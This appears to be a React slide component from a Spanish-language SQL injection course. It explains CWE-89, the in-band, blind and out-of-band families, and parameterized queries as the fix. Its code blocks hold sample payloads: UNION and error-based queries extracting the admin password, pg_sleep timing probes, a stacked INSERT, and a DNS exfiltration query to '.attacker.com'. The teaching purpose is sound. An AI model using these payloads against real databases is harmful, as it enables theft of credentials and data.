import { ShieldAlert, Eye, EyeOff, Radio, Bug } from 'lucide-react';
import { SlideShell, CodeBlock } from '@/components/SlideUI';
import { DataBadge } from '@/components/VisualElements';
import { ExpandableSection } from '@/components/ExpandableSection';

export function SlideWhatIsSqli({ number, total }: { number: number; total: number }) {
  return (
    <SlideShell
      section="Teoría"
      title="¿Qué es SQL Injection?"
      subtitle="CWE-89 · OWASP A03 (2021) / A05 (2025) — una falla que se adapta, no muere"
      number={number}
      total={total}
      accent="red"
    >
      <div className="grid lg:grid-cols-[1fr_1fr] gap-5">
        <div className="space-y-3">
          <div className="rounded-xl border border-red-800/40 bg-red-950/10 p-4">
            <div className="flex items-center gap-2 mb-2">
              <ShieldAlert className="w-5 h-5 text-red-400" />
              <h3 className="text-sm font-semibold text-white">Definición (CWE-89)</h3>
            </div>
            <p className="text-xs text-slate-400 leading-relaxed">
              SQL Injection ocurre cuando un atacante inserta metacaracteres SQL en la entrada de datos
              para alterar la estructura de la consulta. La falla está en la <em>falta de neutralización</em>
              de caracteres especiales, no en el motor SQL en sí.
            </p>
          </div>

          <div className="relative rounded-2xl overflow-hidden h-36">
            <img src="/sqli-taxonomy.webp" alt="SQLi taxonomy" className="w-full h-full object-cover" />
            <div className="absolute inset-0 bg-gradient-to-t from-[#050816] to-transparent" />
            <div className="absolute bottom-2 left-4 text-xs font-mono text-slate-400">3 familias · 5 técnicas</div>
          </div>

          <ExpandableSection
            title="¿Por qué 3 familias y 5 técnicas?"
            icon={<Bug className="w-4 h-4 text-amber-400" />}
            variant="amber"
            defaultOpen={true}
          >
            <p className="mb-2">
              La clasificación se basa en <strong className="text-slate-200">cómo el atacante recibe los datos
              exfiltrados</strong> — el canal de comunicación:
            </p>
            <div className="space-y-2">
              <div>
                <strong className="text-red-400">Familia 1 — In-Band (2 técnicas):</strong>
                <span className="text-slate-400"> El atacante usa el mismo canal HTTP para inyectar y recibir. Es lo más directo.</span>
                <div className="mt-1 ml-3 text-xs text-slate-500">
                  <span className="text-red-400">●</span> <strong>Error-Based</strong>: el error del DBMS contiene datos.
                  <span className="text-red-400 ml-2">●</span> <strong>UNION-Based</strong>: UNION adjunta columnas arbitrarias.
                </div>
              </div>
              <div>
                <strong className="text-amber-400">Familia 2 — Inferential/Blind (2 técnicas):</strong>
                <span className="text-slate-400"> No hay datos visibles. Se infiere por comportamiento.</span>
                <div className="mt-1 ml-3 text-xs text-slate-500">
                  <span className="text-amber-400">●</span> <strong>Boolean-Based</strong>: la app responde distinto si es true/false.
                  <span className="text-amber-400 ml-2">●</span> <strong>Time-Based</strong>: la diferencia está en el tiempo de respuesta.
                </div>
              </div>
              <div>
                <strong className="text-cyan-400">Familia 3 — Out-of-Band (1 técnica principal):</strong>
                <span className="text-slate-400"> Los datos salen por un canal distinto (DNS, HTTP, stacked queries).</span>
                <div className="mt-1 ml-3 text-xs text-slate-500">
                  <span className="text-cyan-400">●</span> <strong>Stacked Queries / DNS exfil</strong>: escribe a otro destino o envía peticiones salientes.
                </div>
              </div>
            </div>
          </ExpandableSection>

          <div className="rounded-xl border border-amber-800/40 bg-amber-950/10 p-4">
            <h4 className="text-sm font-semibold text-amber-400 mb-2">El problema fundamental</h4>
            <p className="text-xs text-slate-400 leading-relaxed">
              SQLi existe porque <strong className="text-slate-200">el código y los datos comparten el mismo canal</strong>.
              Al concatenar entrada del usuario en la cadena SQL, el motor no puede separar instrucciones
              de literales. La solución es forzar la <strong className="text-slate-200">separación estructural</strong>
              con consultas parameterizadas.
            </p>
          </div>
        </div>

        <div className="space-y-3">
          <div className="grid grid-cols-3 gap-2">
            <div className="rounded-lg border border-red-800/40 bg-red-950/20 p-3 text-center">
              <div className="text-xl font-bold text-red-400 font-mono">94%</div>
              <div className="text-[10px] text-slate-500 mt-1">apps con inyección (OWASP 2021)</div>
            </div>
            <div className="rounded-lg border border-amber-800/40 bg-amber-950/20 p-3 text-center">
              <div className="text-xl font-bold text-amber-400 font-mono">274K</div>
              <div className="text-[10px] text-slate-500 mt-1">ocurrencias mapeadas</div>
            </div>
            <div className="rounded-lg border border-blue-800/40 bg-blue-950/20 p-3 text-center">
              <div className="text-xl font-bold text-blue-400 font-mono">A03→A05</div>
              <div className="text-[10px] text-slate-500 mt-1">OWASP 2021 → 2025</div>
            </div>
          </div>

          <ExpandableSection
            title="In-Band — el mismo canal de comunicación"
            icon={<Eye className="w-4 h-4 text-red-400" />}
            variant="red"
            defaultOpen={true}
          >
            <p className="mb-2">
              El atacante <strong className="text-slate-200">envía el payload y recibe los datos por la misma
              petición HTTP</strong>. Es la forma más directa y visible. Si la app muestra errores de la base
              de datos en la respuesta, es Error-Based. Si la app muestra resultados en una tabla o lista,
              UNION-Based permite adjuntar columnas arbitrarias a esos resultados.
            </p>
            <div className="flex flex-wrap gap-1.5 mb-2">
              <DataBadge variant="red">Error-Based</DataBadge>
              <DataBadge variant="red">UNION-Based</DataBadge>
            </div>
            <CodeBlock code={`-- Error-Based: el error revela datos
SELECT * FROM users WHERE id = 1
  AND extractvalue(NULL, CONCAT(0x7e,
    (SELECT password FROM users
     WHERE username='admin')));

-- UNION-Based: adjunta columnas
SELECT name, price FROM products
WHERE category = ''
  UNION SELECT username, password_hash
  FROM users --`} variant="danger" />
          </ExpandableSection>

          <ExpandableSection
            title="Inferential (Blind) — sin datos visibles"
            icon={<EyeOff className="w-4 h-4 text-amber-400" />}
            variant="amber"
            defaultOpen={false}
          >
            <p className="mb-2">
              La app <strong className="text-slate-200">no muestra datos ni errores</strong>. El atacante
              inferencia la información observando <strong className="text-slate-200">diferencias de
              comportamiento</strong>: si la condición es verdadera, la app muestra productos; si es falsa,
              no muestra nada. Con Time-Based, la diferencia está en el tiempo de respuesta.
            </p>
            <div className="flex flex-wrap gap-1.5 mb-2">
              <DataBadge variant="amber">Boolean-Based</DataBadge>
              <DataBadge variant="amber">Time-Based</DataBadge>
            </div>
            <CodeBlock code={`-- Boolean: TRUE muestra productos, FALSE no
' AND ascii(substring((SELECT password_hash
  FROM users WHERE username='admin'),
  1, 1)) > 109 --

-- Time: si TRUE, tarda 5 segundos
' AND (SELECT CASE WHEN
  ascii(substring(...,1,1)) > 109
  THEN pg_sleep(5) ELSE pg_sleep(0) END)--`} variant="danger" />
          </ExpandableSection>

          <ExpandableSection
            title="Out-of-Band — canal alternativo"
            icon={<Radio className="w-4 h-4 text-cyan-400" />}
            variant="cyan"
            defaultOpen={false}
          >
            <p className="mb-2">
              Cuando no hay forma de recibir datos por el canal HTTP (ni directa ni inferencial),
              el atacante fuerza al DBMS a <strong className="text-slate-200">iniciar una conexión saliente</strong>
              a un servidor que controla. Los datos viajan como parte de un nombre de dominio DNS o URL HTTP.
              También incluye <strong className="text-slate-200">stacked queries</strong> para escribir datos
              donde el atacante puede consultarlos después.
            </p>
            <div className="flex flex-wrap gap-1.5 mb-2">
              <DataBadge variant="cyan">Stacked Queries</DataBadge>
              <DataBadge variant="cyan">DNS/HTTP exfil</DataBadge>
            </div>
            <CodeBlock code={`-- Stacked: escribe el flag en otra tabla
'; INSERT INTO exfil_data
  SELECT flag_value FROM flag_secrets --

-- DNS exfil (conceptual):
SELECT * FROM users WHERE username =
  'x' || (SELECT password_hash FROM users
   WHERE username='admin') || '.attacker.com'`} variant="danger" />
          </ExpandableSection>
        </div>
      </div>
    </SlideShell>
  );
}
